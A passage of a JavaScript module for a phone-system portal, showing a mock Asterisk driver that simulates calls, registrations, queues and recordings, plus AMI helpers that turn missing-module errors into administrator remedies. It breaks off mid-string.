import fs from 'node:fs';
import path from 'node:path';
import { decrypt } from '../lib/secrets.js';
import { db } from '../db/index.js';
import { storedJson, storedNumbers, whileGenerating } from '../lib/config-safe.js';
import { blockPatterns, describeBlock } from '../lib/call-blocks.js';
import { FEATURE_CODES } from '../lib/feature-codes.js';
import { holderOf, parkedNumbers } from '../lib/numbering.js';
import { SERVICE_NUMBERS } from '../lib/service-numbers.js';
import { outboundCeiling } from '../lib/outbound-ceiling.js';
import {
  internationalAllowed, premiumAllowed, nanpAllowedRegex, premiumRegex, tollBlocked, spendBlocked, tollFreeRegex, outsideE164,
  sendingOnStopped,
} from '../lib/dial-permissions.js';
import { recordCeilingHit } from './ceiling-alerts.js';
import {
  recordEmergencyCall, recordAlertOutcome, recordEmergencyCallFailure, recordEmergencyCallRetry, deviceFor,
} from './emergency-notice.js';
import { noteEmergencyRecord, recordLateEmergencies } from './late-emergency.js';
import { NOTIFY_TARGET, notifyTarget, alertLine } from '../lib/emergency-notify.js';
import { EMERGENCY_ENDPOINT, companionOf } from '../lib/emergency-route.js';
import { spamListFor, spamSettingsFor, spamHeaders, verstatHeaders } from './spam.js';
import { recordQuality } from './call-quality.js';
import { AmiClient } from './ami.js';
import { callWatch } from './call-watch.js';
import { cdrKey, reconcileCdrs } from './cdr-backfill.js';
import { scheduleTollCheck, tollKind } from './toll-guard.js';
import { countsAsOutside, scheduleTotalCheck } from './spend-guard.js';
import { switchTimeToUtc } from '../lib/switch-time.js';
import { devicesOnLine, isTestPhone, realDevices, ringColumns, ringable, silenced } from '../lib/ring-set.js';
import { hasTestPhones, testCallable, testPhoneAddresses } from '../lib/test-phone-calls.js';
import { GRACEFUL_RELOADS } from './apply-config.js';
import { rateCall, defaultDeckFor, taxPctFor, pricedAsRung } from './rating.js';
import { emergencyIdentity, emergencyCallback, callbackNumbers, callbackE164, locationFor } from './e911.js';
import { EMERGENCY_ONLY } from '../lib/emergency-only.js';
import {
  settingsFor, policyFor, storageRoot, onDemandAllowed, touchSounds, touchCode, pauseCode,
  ON_DEMAND_CONSENT, relativePathFor, fileExists, wavSeconds,
} from './recording.js';
import { decide, resolveExtension, record, recordSimulated } from './recording-store.js';
import { presentableNumbers, presentedBy } from './caller-id.js';
import { dnoNumbers, DNO_LIMIT } from './trust.js';
import { PROBE, comesBack, testCallSettings } from './test-calls.js';
import { faxRoot, recordInbound } from './fax-store.js';
import { externalDigits, destinationLabel } from '../lib/destinations.js';
// One decision, shared with the provisioning templates: what the switch
// offers a handset and what the handset is provisioned to answer with have to
// match, and when they drift the call connects unencrypted in silence.
import {
  sdesTransport, srtpRequired, isWebSocket, dtmfMode, trunkCodecs, trunkT38,
  appQualifySeconds,
} from '../lib/sip.js';
import { offeredCodecs } from '../lib/switch-codecs.js';
import { pushStatus, wakeInstalls, notifyInstalls, markWakeMissed } from './push-provider.js';
import { AI_ENDPOINT, agentDialTarget, aiProvider, intentSlug } from './ai-receptionist.js';
import { LEG_FAMILY, aiLegEnded, chargeFromRecord, collectAiLegs, legEndLines } from './ai-usage.js';
import { groupMailbox, recordGroupCall } from './ring-groups.js';
import { ivrMailbox, recordIvrEvent } from './ivrs.js';
import { audit } from '../lib/audit.js';
import { recordQueueEvent, settleStaleQueueCalls, callerJoined, queueByName } from './queue-events.js';
import { renderQueueAgents, renderSupervisor, agentControlExten, PAUSE_REASONS } from './queue-dialplan.js';
import { promptPathFor, mohClassFor } from './media-refs.js';
import { ASK_EVENT, ASK_PROMPTS, asksFirst, forwardPlan, renderForwardOut, renderStarCodes, alwaysForward } from './forward-dialplan.js';
import { forwardAsked } from './forward-confirm.js';
import { keep, phoneNamed } from '../lib/dialplan-filter.js';
import { renderHotDesk, renderHotDeskList, hotDeskEvent } from './hotdesk.js';
import { askForPin, askWhichMailbox, mailboxPinEvent, renderMailboxLogins } from './mailbox-lock.js';
import { schedulesOf, scheduleFor, hoursOf, holidaysOf, zoneOf, canonicalZone } from './schedules.js';
import { featureCodeUsed } from './feature-code-events.js';
import {
  PAUSE_EVENT, pausedCalls, pausesFound, pausesMeasured, recordingBegan, recordingKeyPressed, recordingOver,
} from './recording-key.js';
import { recordDialRefusal } from './dial-refusals.js';
import { contactAddress } from '../lib/known-addresses.js';
import { dialsEmergency, endpointOf, unexplainedLegs, withEndRefused } from './protected-calls.js';

/**
 * Asterisk integration.
 *
 * Two drivers behind one interface:
 *   ami  -- talks to a real Asterisk over the Manager Interface
 *   mock -- simulates a live switch from the portal's own data, so the
 *           demo shows moving call state with no PBX attached
 *
 * Select with ASTERISK_DRIVER=ami|mock (default mock).
 */

const endpointId = (tenantSlug, number) => `${tenantSlug}-${number}`;

/**
 * The devices that ring for a line, by extension number.
 *
 * Endpoints are named after *devices* -- `[acme-k3j9x2]`, one per handset,
 * app or softphone, with whatever tail the username was minted with -- and
 * an extension is the line those devices share. A line's own dialplan has
 * always rung its devices. Everything else that reached a line -- a ring
 * group, a paging group, a queue's sign-in key, click-to-call -- dialled
 * `PJSIP/<slug>-<number>`, an endpoint named after the extension, which
 * exists only where a device happened to be given that exact username: the
 * demo seed, and every test fixture. On a real account the devices are
 * `acme-k3j9x2`, the group dialled `PJSIP/acme-1001`, Asterisk answered
 * CHANUNAVAIL for a name it had never heard of, and nobody's phone rang.
 *
 * So the line is resolved to its devices here, once, with the same rule the
 * extension's own dialplan uses: active devices, and not one held by a
 * disabled login -- that person has no service, wherever the handset sits.
 * A line with nothing on it resolves to nothing, and the caller says so
 * rather than dialling a name.
 *
 * Read at render time, like the extension's own list: the dialplan is
 * regenerated whenever a device changes.
 *
 * A test phone is not one of them (see TEST_PHONE in lib/ring-set.js): it
 * rings when its own line is called, which that line's block sees to, and
 * never as a member of a group or a queue, or for a click-to-call.
 */
export function lineDevices(tenantId, number) {
  return realDevices(devicesOnLine(tenantId, number)).map((d) => d.sip_username);
}

/*
 * devicesOnLine and ringable live in lib/ring-set.js, where
 * the app's configuration and the push doctor read them without importing
 * this whole generator. ringable is re-exported here because every path
 * that rings a line reads it from this module.
 */
export { ringable };

/** The devices that ring for a line: lineDevices, narrowed by ringable. */
export function ringingDevices(tenantId, number) {
  return ringable(realDevices(devicesOnLine(tenantId, number))).map((d) => d.sip_username);
}

/**
 * What a Dial() at this line rings, as the `&`-joined string it takes; ''
 * for a line with nothing to ring. The devices that ring, not every device
 * on the line -- see ringable. A Page() wants every handset and builds its
 * own list from lineDevices.
 */
export function lineTargets(tenantId, number) {
  return ringingDevices(tenantId, number).map((s) => `PJSIP/${s}`).join('&');
}

/**
 * A caller id field from AMI, or an empty string.
 *
 * Asterisk does not leave an unset caller id empty: it writes the literal
 * string `<unknown>`, and every consumer that treats a header as text is
 * therefore holding a nine-character name. Passed through, it reaches a park
 * slot on a phone reading "<unknown>" -- and, worse, it is truthy, so every
 * piece of code that fills a gap "only when the switch said nothing" decides
 * the switch said something and leaves it alone.
 *
 * Both spellings, and the empty-ish ones, because a channel driver that had
 * nothing to report has said the same thing whichever way it spelled it.
 */
const cid = (value) => {
  const text = String(value ?? '').trim();
  if (!text) return '';
  const lowered = text.toLowerCase();
  return lowered === '<unknown>' || lowered === 'unknown' || lowered === 'anonymous' ? '' : text;
};


/** Why the call a phone is on, or that is ringing it, may not be ended from the portal, or null. */
const endRefusedOn = (rows, endpoint) =>
  rows.find((c) => c.end_refused && endpointOf(c.channel) === endpoint)?.end_refused ?? null;

/**
 * Whether a bridge only keeps channels waiting, as a parking lot does. All the
 * calls in one lot are in one bridge, and have nothing to do with each other.
 */
const holds = (bridge) => bridge.BridgeTechnology === 'holding_bridge' || bridge.BridgeType === 'parking';

/** How many legs the switch is asked about for one list, all at once, and how long it has to answer. */
const LEGS_ASKED = 100;
const ASK_MS = 2_000;

/** Why a phone was not told to read its file again: most restart to do it, and drop the call they are on. */
const ON_EMERGENCY_CALL =
  'it is on a call that is, or may be, an emergency one, and most phones restart when they are told this, which '
  + 'would end the call. Try again when the call is over';

// ------------------------------------------------------------------ mock ---

class MockDriver {
  constructor({ watch = callWatch } = {}) {
    this.name = 'mock';
    this.channels = new Map();
    this.watch = watch;
    this.startedAt = Date.now();
    this.timer = setInterval(() => this.#tick(), 3000);
    this.timer.unref?.();
    this.#tick();
  }

  get connected() {
    return true;
  }

  async status() {
    const uptime = Math.floor((Date.now() - this.startedAt) / 1000);
    return {
      driver: 'mock',
      connected: true,
      version: 'Asterisk 20.9.0 (simulated)',
      version_short: '20.9.0 (simulated)',
      version_error: null,
      ami_version: null,
      cdr_enabled: true,
      realtime_enabled: false,
      system_name: null,
      uptime_seconds: uptime,
      active_channels: this.channels.size,
      active_calls: Math.ceil(this.channels.size / 2),
      reload_pending: false,
    };
  }

  async listChannels(tenantIds = null) {
    // on_demand carries who started the recording, which is nobody's business
    // outside this driver -- the page needs to know only that one is running.
    const all = [...this.channels.values()].map(({ on_demand, recording_paused, ...c }) => ({
      ...c,
      recording: Boolean(on_demand),
      recording_paused: Boolean(on_demand && recording_paused),
    }));
    // The same judgement as on a real switch, from the one leg there is and
    // the carrier's, which a simulated call does not have.
    const known = new Map();
    const legs = all.flatMap((c) => {
      const leg = { uniqueid: c.uniqueid, linkedid: c.uniqueid, channel: c.channel, tenant_id: c.tenant_id, duration: c.duration };
      if (c.direction !== 'inbound') return [{ ...leg, application: 'Dial', data: `PJSIP/${c.connected}@simulated` }];
      known.set(`${c.uniqueid}-in`, { arrived: c.connected });
      return [leg, { ...leg, uniqueid: `${c.uniqueid}-in`, channel: 'PJSIP/simulated-0' }];
    });
    const rows = withEndRefused(all, legs, known);
    if (!tenantIds) return rows;
    const set = new Set(tenantIds);
    return rows.filter((c) => set.has(c.tenant_id));
  }

  async endRefusedOn(endpoint) {
    return endRefusedOn(await this.listChannels(), endpoint);
  }

  /**
   * Trunk state on the simulated switch.
   *
   * Deliberately reports what the row asks for rather than inventing a
   * failure, so a demo does not show a broken carrier -- but it comes through
   * the same shape as the real driver, so the page cannot be written against
   * a field only one of them has.
   */
  async listTrunks() {
    return db
      .prepare('SELECT * FROM trunks ORDER BY id')
      .all()
      .map((t) => {
        const wantsRegistration = Boolean(t.registration && t.username);
        const up = t.status !== 'disabled';
        return {
          id: t.id,
          name: t.name,
          provider: t.provider,
          host: t.host,
          registration: wantsRegistration,
          live_state: up ? (wantsRegistration ? 'Registered' : 'Reachable') : 'Stopped',
          registered: up,
          on_switch: true,
          detail: null,
          simulated: true,
        };
      });
  }

  /**
   * Which lines have a handset actually registered right now.
   *
   * Separate from listRegistrations(), which asks the switch over AMI and
   * returns a row per device. This is read on the directory request the app
   * makes every time it comes to the front, so it costs one query and the
   * contact map already in memory, and never a round trip.
   *
   * The question it answers is the one a BLF lamp cannot: dialog-info reports
   * calls, and a phone that is unplugged has no calls in exactly the way a
   * phone sitting idle has no calls. Asterisk renders both as a terminated
   * dialog, so a key watching an unplugged desk phone showed it free -- and
   * somebody rang a phone in a drawer.
   *
   * Returns a Set of extension numbers. A line with several handsets counts as
   * registered if any one of them is, which is the same rule the hint uses:
   * one line ringing in two places is reachable while either answers. A test
   * phone is not a handset: nobody is at it.
   */
  registeredExtensions(tenantId) {
    const rows = db
      .prepare(
        `SELECT d.id, d.status, e.number
           FROM devices d
           JOIN extensions e ON (d.extension_id = e.id OR d.hotdesk_extension_id = e.id)
          WHERE d.tenant_id = ? AND d.kind != 'test_phone'`,
      )
      .all(tenantId);
    // The same deterministic rule listRegistrations() uses, so the simulated
    // switch does not contradict itself between two screens.
    return new Set(
      rows.filter((r) => r.status === 'active' && (r.id * 7919) % 10 < 8).map((r) => String(r.number)),
    );
  }

  /** Registrations are per device -- a device is the thing that registers. */
  async listRegistrations(tenantIds = null) {
    const filter = tenantIds?.length
      ? `WHERE d.tenant_id IN (${tenantIds.map(() => '?').join(',')})`
      : '';
    const rows = db
      .prepare(
        `SELECT d.id, d.tenant_id, d.sip_username, d.label, d.kind, d.status,
                d.vendor, d.model, e.number, e.display_name
           FROM devices d
           LEFT JOIN extensions e ON e.id = d.extension_id ${filter}`,
      )
      .all(...(tenantIds ?? []));
    return rows.map((r) => {
      // Deterministic per-device so the view doesn't flicker each poll.
      const online = r.status === 'active' && (r.id * 7919) % 10 < 8;
      return {
        endpoint: r.sip_username,
        tenant_id: r.tenant_id,
        device_id: r.id,
        kind: r.kind,
        device_label: r.label,
        extension: r.number ?? '',
        display_name: r.display_name ?? r.label,
        state: online ? 'Reachable' : 'Unreachable',
        // The same two names the AMI driver returns, which it says it shares
        // with this one so the screens need not know which switch they are
        // looking at -- and this driver did not have them. Every caller that
        // asked `registered` got undefined and read it as "no", so on a
        // simulated switch the Re-read and Restart buttons refused every
        // handset as unregistered, on the same screen that had just drawn it
        // Reachable. Derived from `online` rather than set true, so the driver
        // does not start contradicting its own state column instead.
        registered: online,
        on_switch: true,
        contact: online ? `sip:${r.sip_username}@${192 + (r.id % 60)}.0.2.${10 + (r.id % 200)}:5060` : '',
        latency_ms: online ? 8 + ((r.id * 13) % 60) : null,
        user_agent: online
          ? [r.vendor, r.model].filter(Boolean).join(' ') ||
            ['Yealink T54W', 'Polycom VVX 450', 'Zoiper', 'Grandstream GXP2170'][r.id % 4]
          : '',
      };
    });
  }

  /**
   * Nothing is parked on a switch that cannot park.
   *
   * Deliberately empty rather than invented, unlike the registrations above.
   * A made-up registration shows a demo what a working estate looks like; a
   * made-up parked call shows somebody a caller waiting in slot 71 who cannot
   * be collected, because there is no call. The orbit and its slots come from
   * the database either way, so the page still draws the whole lot -- all of
   * it free, which is the truth here.
   */
  async listParkedCalls() {
    return [];
  }

  async originate({ tenantId, from, to, device, timeoutMs }) {
    const tenant = db.prepare('SELECT * FROM tenants WHERE id=?').get(tenantId);
    const id = `mock-${Date.now().toString(36)}`;
    this.channels.set(id, {
      uniqueid: id,
      tenant_id: tenantId,
      tenant: tenant?.name ?? '',
      // The device that would ring, named as the AMI driver names it.
      channel: `PJSIP/${device ?? lineDevices(tenantId, from)[0] ?? endpointId(tenant?.slug ?? 'x', from)}-${id.slice(-6)}`,
      caller: from,
      connected: to,
      direction: 'outbound',
      state: 'Ring',
      started_at: new Date().toISOString(),
      duration: 0,
    });
    this.#watched('begins', this.channels.get(id));
    // Everybody picks up on a simulated switch.
    return { success: true, uniqueid: id, ...(timeoutMs ? { outcome: Promise.resolve('answered') } : {}) };
  }

  /**
   * A queue on the simulated switch: the callers the portal has recorded as
   * still waiting, and each agent's state from the portal's own rows. The
   * same shape as the AMI driver's, so the wallboard cannot depend on a field
   * only one of them has.
   */
  async queueStatus(name) {
    const queue = queueByName(name);
    if (!queue) return { found: false, params: null, members: [], entries: [] };
    const members = db
      .prepare(
        `SELECT m.paused, m.paused_reason, e.number FROM queue_members m
           JOIN extensions e ON e.id = m.extension_id WHERE m.queue_id = ?`,
      )
      .all(queue.id)
      .flatMap((m) =>
        lineDevices(queue.tenant_id, m.number).map((d) => ({
          Queue: name,
          Name: m.number,
          Interface: `PJSIP/${d}`,
          Status: '1',
          Paused: m.paused ? '1' : '0',
          PausedReason: m.paused_reason ?? '',
          InCall: '0',
        })),
      );
    const entries = db
      .prepare(
        `SELECT uniqueid, caller_num, caller_name,
                cast(strftime('%s','now') AS INTEGER) - cast(strftime('%s', entered_at) AS INTEGER) AS wait
           FROM queue_calls WHERE queue_id = ? AND outcome = 'waiting' ORDER BY entered_at`,
      )
      .all(queue.id)
      .map((c, i) => ({ Queue: name, Position: String(i + 1), Uniqueid: c.uniqueid, CallerIDNum: c.caller_num, CallerIDName: c.caller_name, Wait: String(c.wait) }));
    return { found: true, params: { Queue: name, Calls: String(entries.length) }, members, entries };
  }

  /** Nothing to pause on a simulated switch: the portal's rows are the state. */
  async agentControl() {
    return { success: true, message: 'simulated' };
  }

  async monitorCall({ tenantId, supervisorNumber }) {
    if (!lineDevices(tenantId, supervisorNumber).length) {
      return { success: false, message: `No handset is set up on ${supervisorNumber}` };
    }
    return { success: true, message: 'simulated' };
  }

  async hangup(uniqueid) {
    const ch = this.channels.get(uniqueid);
    if (ch) this.#watched('ends', ch);
    recordingOver(uniqueid);
    return { success: this.channels.delete(uniqueid) };
  }

  /**
   * Starts recording a call already in progress.
   *
   * The audio is written when the call ends, not now, because the recording
   * runs from this moment to the hangup and its length is not known until
   * then. Pressing stop finishes it early, which is the same thing happening
   * sooner.
   */
  async recordChannel({ uniqueid, startedBy = '' }) {
    const ch = this.channels.get(uniqueid);
    if (!ch) return { success: false, message: 'That call has already ended' };
    if (ch.on_demand) return { success: true, already: true, message: 'This call is already being recorded' };
    ch.on_demand = { started_at: new Date().toISOString(), at_second: ch.duration, started_by: startedBy };
    // A new recording starts unpaused, whatever the last one was.
    ch.recording_paused = false;
    return { success: true, message: 'Recording started' };
  }

  async recordingsOn({ uniqueid }) {
    const ch = this.channels.get(uniqueid);
    return ch?.on_demand ? [{ uniqueid, channel: ch.channel, path: '' }] : [];
  }

  async channelOf(uniqueid) {
    return this.channels.get(uniqueid)?.channel ?? null;
  }

  async setRecordingKeyResult() {
    return { success: true, message: 'simulated' };
  }

  /** Pausing writes silence for the paused stretch, as the real switch does. */
  async pauseRecordChannel({ uniqueid, paused }) {
    const ch = this.channels.get(uniqueid);
    if (!ch) return { success: false, message: 'That call has already ended' };
    if (!ch.on_demand) return { success: false, message: 'This call is not being recorded' };
    ch.recording_paused = Boolean(paused);
    return { success: true, message: paused ? 'Recording paused' : 'Recording resumed' };
  }

  async stopRecordChannel({ uniqueid }) {
    const ch = this.channels.get(uniqueid);
    if (!ch) return { success: false, message: 'That call has already ended' };
    if (!ch.on_demand) return { success: false, message: 'This call is not being recorded' };
    this.#writeOnDemand(ch, null);
    recordingOver(uniqueid);
    ch.on_demand = null;
    ch.recording_paused = false;
    return { success: true, message: 'Recording stopped' };
  }

  async reload() {
    // The same shape the AMI driver answers with, so the screen and the
    // audit entry read the same on a laptop as on a switch.
    const reloads = GRACEFUL_RELOADS.map((command) => ({ command, ok: true, detail: 'simulated' }));
    return { success: true, reloads, message: `${reloads.length} modules reloaded gracefully (simulated)` };
  }

  async reloadModule(name) {
    return { success: true, message: `module reload ${name} issued (simulated)` };
  }

  async setNightMode(tenantId, mode, scheduleId = null) {
    return { success: true, simulated: true, mode, message: `night mode ${mode}${scheduleId ? ` for schedule ${scheduleId}` : ''} (simulated)` };
  }

  async setHotDeskLock(tenantId, number, until) {
    return { success: true, simulated: true, message: `hot desk lock ${tenantId}/${number} until ${until} (simulated)` };
  }

  async setMailboxLock(tenantId, mailbox, door, until) {
    return { success: true, simulated: true, message: `mailbox lock ${tenantId}/${mailbox} (${door}) until ${until} (simulated)` };
  }

  async setHotDeskResult(tenantId, endpoint, verdict) {
    return { success: true, simulated: true, message: `hot desk ${tenantId}/${endpoint}: ${verdict} (simulated)` };
  }

  async setFeatureResult(tenantId, endpoint, id, verdict) {
    return { success: true, simulated: true, message: `phone code ${tenantId}/${endpoint} ${id}: ${verdict} (simulated)` };
  }

  async setForwardAskResult(tenantId, id, answer) {
    return { success: true, simulated: true, message: `forwarded call ${tenantId}/${id}: ${answer} (simulated)` };
  }

  async notifyEndpoint(endpoint, event = 'check-sync') {
    if (await this.endRefusedOn(endpoint)) return { success: false, simulated: true, message: ON_EMERGENCY_CALL };
    return {
      success: true,
      simulated: true,
      message: `NOTIFY ${event} to ${endpoint} (simulated — no phone was told anything)`,
    };
  }

  /** Churns simulated channels: age the live ones, start a few new ones. */
  #tick() {
    for (const [id, ch] of this.channels) {
      ch.duration += 3;
      if (ch.state === 'Ring' && ch.duration > 4) {
        ch.state = 'Up';
        this.#watched('answered', ch);
      }
      const maxLife = 40 + ((id.length * 17) % 200);
      if (ch.duration > maxLife) {
        this.channels.delete(id);
        recordingOver(id);
        this.#watched('ends', ch);
        this.#writeCdr(ch);
      }
    }

    const tenants = db.prepare(`SELECT * FROM tenants WHERE status='active'`).all();
    for (const tenant of tenants) {
      // Small, tenant-size-weighted chance of a new call each tick.
      const exts = db
        .prepare(`SELECT * FROM extensions WHERE tenant_id=? AND status='active'`)
        .all(tenant.id);
      if (!exts.length) continue;
      const chance = Math.min(0.5, exts.length / 40);
      if (Math.random() > chance) continue;

      const ext = exts[Math.floor(Math.random() * exts.length)];
      const inbound = Math.random() < 0.45;
      const did = db.prepare('SELECT * FROM dids WHERE tenant_id=? LIMIT 1').get(tenant.id);
      const id = `mock-${Math.random().toString(36).slice(2, 10)}`;
      this.channels.set(id, {
        uniqueid: id,
        tenant_id: tenant.id,
        tenant: tenant.name,
        channel: `PJSIP/${endpointId(tenant.slug, ext.number)}-${id.slice(-6)}`,
        caller: inbound ? randomPhone() : ext.number,
        connected: inbound ? did?.e164 ?? ext.number : randomPhone(),
        direction: inbound ? 'inbound' : 'outbound',
        // The line this call belongs to, carried rather than only baked into
        // the channel string. On a simulated inbound call the extension
        // appears nowhere else -- caller is an outside number and connected is
        // the DID -- which is exactly the shape that made a Recents tab
        // filtered on src/dst look empty against demo data.
        line: String(ext.number),
        state: 'Ring',
        started_at: new Date().toISOString(),
        duration: 0,
      });
      this.#watched('begins', this.channels.get(id));
    }
  }

  /** What the real switch would have said as this happened, for whoever follows who is on the phone. */
  #watched(what, ch) {
    const phone = `${ch.channel.replace(/-[^-]*$/, '')}-1`;
    const [first, leg] = [ch.uniqueid, `${ch.uniqueid}.1`];
    const inbound = ch.direction === 'inbound';
    const [caller, called] = [{ Channel: inbound ? 'PJSIP/trunk-0-1' : phone, Uniqueid: first, Linkedid: first }, { Channel: phone, Uniqueid: leg, Linkedid: first }];
    const dial = { ...caller, DestChannel: phone, DestUniqueid: leg, DestLinkedid: first, CallerIDNum: ch.caller };
    const events = {
      begins: [{ Event: 'Newchannel', ...caller, Exten: ch.connected }, ...(inbound ? [{ Event: 'Newchannel', ...called }, { Event: 'DialBegin', ...dial }] : [])],
      answered: [{ Event: 'Newstate', ...(inbound ? called : caller), ChannelStateDesc: 'Up' }, ...(inbound ? [{ Event: 'DialEnd', ...dial, DialStatus: 'ANSWER' }] : [])],
      ends: [...(inbound ? [{ Event: 'Hangup', ...called }] : []), { Event: 'Hangup', ...caller }],
    }[what];
    try {
      for (const e of events) this.watch.event(e).forEach(pushMissed);
    } catch (err) {
      console.error(`[calls] lost track of who is on the phone: ${err.message}`);
      this.watch.forget();
    }
  }

  #writeCdr(ch) {
    try {
      const tenant = db.prepare('SELECT * FROM tenants WHERE id=?').get(ch.tenant_id);
      if (!tenant) return;
      const deck = defaultDeckFor(tenant);
      const billsec = Math.max(0, ch.duration - 4);
      const calldate = new Date().toISOString().replace('T', ' ').slice(0, 19);
      const r = deck
        ? rateCall({
            deckId: deck.id,
            dialed: ch.connected,
            billsec,
            direction: ch.direction,
            taxPct: taxPctFor(tenant),
            calldate,
          })
        : { millicentsPerMin: 0, costCents: 0, taxCents: 0 };
      const info = db
        .prepare(
          `INSERT INTO cdrs (tenant_id, uniqueid, calldate, clid, src, dst, direction, channel,
                             disposition, duration, billsec, rate_millicents, cost_cents, tax_cents,
                             line_extension, linkedid)
           VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)`,
        )
        .run(
          ch.tenant_id,
          ch.uniqueid,
          calldate,
          `"${ch.caller}" <${ch.caller}>`,
          ch.caller,
          ch.connected,
          ch.direction,
          ch.channel,
          'ANSWERED',
          ch.duration,
          billsec,
          r.millicentsPerMin,
          r.costCents,
          r.taxCents,
          ch.line ?? '',
          ch.uniqueid,
        );
      this.#maybeRecord(ch, Number(info.lastInsertRowid), billsec);
      // A one-touch recording still running when the call ended finishes here.
      if (ch.on_demand) {
        this.#writeOnDemand(ch, Number(info.lastInsertRowid));
        ch.on_demand = null;
      }
    } catch (err) {
      console.error('[asterisk:mock] cdr write failed', err.message);
    }
  }

  /**
   * Files a recording somebody started part-way through a call.
   *
   * Its own row rather than an extension of the automatic one: it covers a
   * different span of the call, it was a person's decision rather than the
   * account's policy, and both can exist on the same call.
   */
  #writeOnDemand(ch, cdrId) {
    const started = ch.on_demand;
    if (!started) return;
    const extension = resolveExtension({
      tenantId: ch.tenant_id,
      direction: ch.direction,
      channel: ch.channel,
      src: ch.caller,
      dst: ch.connected,
    });
    const seconds = Math.max(1, ch.duration - started.at_second);
    try {
      const rec = recordSimulated({
        tenantId: ch.tenant_id,
        extension,
        uniqueid: ch.uniqueid,
        direction: ch.direction,
        src: ch.caller,
        dst: ch.connected,
        startedAt: started.started_at,
        duration: seconds,
        triggerType: 'on_demand',
        startedBy: started.started_by,
        consent: ON_DEMAND_CONSENT,
      });
      if (rec && cdrId) db.prepare('UPDATE recordings SET cdr_id=? WHERE id=?').run(cdrId, rec.id);
    } catch (err) {
      console.error('[asterisk:mock] on-demand recording write failed', err.message);
    }
  }

  /**
   * Applies the account's recording policy to a simulated call, and writes a
   * real (if short) WAV when it says to.
   *
   * Playable audio rather than an empty file on purpose: a recordings page
   * with a dead player looks finished and is not, and the player, the seek
   * bar and the duration are exactly where these UIs go wrong.
   */
  #maybeRecord(ch, cdrId, billsec) {
    // Resolved from the channel, which names the line whichever way the call
    // was going. Guessing here would attribute somebody's call to whoever
    // happens to hold the lowest extension number.
    const extension = resolveExtension({
      tenantId: ch.tenant_id,
      direction: ch.direction,
      channel: ch.channel,
      src: ch.caller,
      dst: ch.connected,
    });
    if (!extension) return;

    const { record: shouldStore } = decide({
      tenantId: ch.tenant_id,
      extension,
      direction: ch.direction,
    });
    if (!shouldStore || billsec <= 0) return;

    try {
      recordSimulated({
        tenantId: ch.tenant_id,
        extension,
        uniqueid: ch.uniqueid,
        direction: ch.direction,
        src: ch.caller,
        dst: ch.connected,
        startedAt: ch.started_at ?? new Date().toISOString(),
        duration: billsec,
      });
    } catch (err) {
      console.error('[asterisk:mock] recording write failed', err.message);
    }
  }
}

function randomPhone() {
  const area = [212, 312, 415, 617, 702, 813, 917][Math.floor(Math.random() * 7)];
  return `1${area}${String(Math.floor(1000000 + Math.random() * 8999999))}`;
}

// ------------------------------------------------------------------- AMI ---

// Exported for tests: reload() reads Asterisk's prose to decide whether the
// command was accepted, and that decision is worth pinning.
/**
 * What Asterisk said when a check-sync NOTIFY did not go, in words that name
 * the fix.
 *
 * The one that matters is "Invalid/unknown command: PJSIPNotify". Passed
 * through raw it sends somebody looking for a typo, and there is none: the
 * action is spelled correctly and does not exist on that switch, because
 * `res_pjsip_notify.so` is not loaded.
 *
 * That module is the only thing on this platform that needs loading for one
 * feature and nothing else, so a switch can be entirely healthy -- registering
 * phones, carrying calls, answering every other AMI action here -- and still
 * not have it. Nothing else complains, and the button that needs it reported
 * Asterisk's sentence as though it were a result.
 */
/**
 * Asterisk's two spellings for "I do not have that action".
 *
 * Shared by the sentence below and by the retry that loads the module, so the
 * two cannot drift into disagreeing about which refusal this is -- a portal
 * that offers to fix a fault it then declines to recognise, or the reverse.
 */
export function missingNotifyModule(message) {
  return /invalid\/unknown command|unknown action/i.test(String(message ?? ''));
}

/**
 * What to do about a switch that would not load the module, in its own words.
 *
 * Quoting Asterisk was an improvement on saying nothing and is still not an
 * answer: "Unable to load module res_pjsip_notify.so" and "Permission denied"
 * are two entirely different jobs -- one is a package to install or a build to
 * redo, the other is a line in manager.conf -- and a reader who does not
 * already know which is which is no better off for having the sentence.
 *
 * Deliberately not a guess when it is neither. A wrong instruction here costs
 * somebody a rebuild of their switch for nothing.
 */
/**
 * What to say when the portal tried to load it and could not.
 *
 * Written instead of `notifyFailure()` rather than appended to it, because
 * that paragraph tells the reader to run `module load res_pjsip_notify.so` --
 * which is the exact thing that has just been tried on their behalf and
 * failed. Instructions that have already been proved not to work are worse
 * than none: they send somebody to a terminal to watch the same refusal.
 *
 * The remedy leads, because it is the part to act on. The switch's own words
 * follow it, so the diagnosis can be checked rather than taken on trust.
 */
export function notifyUnloadable(remedy, why) {
  return (
    'This Asterisk cannot send a check-sync NOTIFY: res_pjsip_notify.so is not loaded, and the '
    + 'portal could not load it either. '
    + (remedy ? `${remedy} ` : '')
    + `(The switch said: ${why}.) `
    + 'Nothing else here needs it: phones still fetch their files normally, they just cannot be '
    + 'told to go and re-read one.'
  );
}

export function loadRemedy(said) {
  const text = String(said ?? '');
  if (/not found|Unable to load|does not exist|No such module|declin|could not be loaded/i.test(text)) {
    // Two causes, and Asterisk words them identically over AMI: a module that
    // is not installed, and one that is installed and refuses to start. The
    // config file leads because it is the one this platform causes, it is the
    // cheaper of the two to check, and it is the cause that survives exactly
    // the fix somebody would otherwise try -- rebuilding Asterisk with the
    // module switched on, restarting, and getting the same sentence back.
    return (
      'Check /etc/asterisk/pjsip_notify.conf exists. res_pjsip_notify.so reads that file when it '
      + 'loads and DECLINES TO LOAD AT ALL if it is missing, so a switch that has the module '
      + 'built still reports the action as unavailable -- and rebuilding Asterisk does not fix it. '
      + 'Copy deploy/asterisk/pjsip_notify.conf from this repository to /etc/asterisk/, then: '
      + 'sudo asterisk -rx "module load res_pjsip_notify.so". If the file is already there, then '
      + 'the module really is absent: check with ls /usr/lib*/asterisk/modules/ | grep notify -- on '
      + 'a packaged Asterisk it ships in asterisk-modules, and on a source build it needs '
      + 'res_pjsip_notify switched on under Resource Modules in "make menuselect", then '
      + '"make && make install" and a restart.'
    );
  }
  if (/permission|not permitted|denied/i.test(text)) {
    return (
      'The portal\'s AMI user is not allowed to load a module. Add "system" to the write= line of '
      + 'the [portal] user in manager.conf, then: sudo asterisk -rx "manager reload".'
    );
  }
  if (/not connected|timed out/i.test(text)) {
    return 'The portal could not reach the switch to try. Run: node scripts/asterisk-doctor.mjs';
  }
  return '';
}

export function notifyFailure(message) {
  if (missingNotifyModule(message)) {
    return (
      'This Asterisk cannot send a check-sync NOTIFY: the PJSIPNotify action is not available, '
      + 'which means res_pjsip_notify.so is not loaded. At the Asterisk CLI run '
